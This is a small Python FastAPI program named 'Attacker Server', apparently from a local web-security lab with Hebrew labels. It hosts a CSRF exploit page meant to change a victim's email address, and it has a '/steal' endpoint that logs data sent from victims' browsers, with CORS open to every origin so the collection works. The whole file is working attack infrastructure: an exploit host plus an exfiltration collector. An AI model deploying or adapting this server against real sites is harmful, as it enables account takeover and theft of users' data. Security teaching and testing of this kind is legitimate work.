from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, FileResponse
from fastapi.middleware.cors import CORSMiddleware

app = FastAPI(title="Attacker Server")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

@app.get("/", response_class=HTMLResponse)
async def index():
    return """
    <h2>שרת התוקף (127.0.0.1:4000)</h2>
    <ul>
      <li><a href="/exploit/csrf">מתקפת CSRF לשינוי אימייל</a></li>
    </ul>
    """

@app.get("/exploit/csrf")
async def csrf_page():
    return FileResponse("exploits/csrf.html")

@app.get("/steal")
async def steal_data(data: str = ""):
    print(f"\n[!!!] DATA STOLEN FROM VICTIM: {data}\n")
    return {"status": "received"}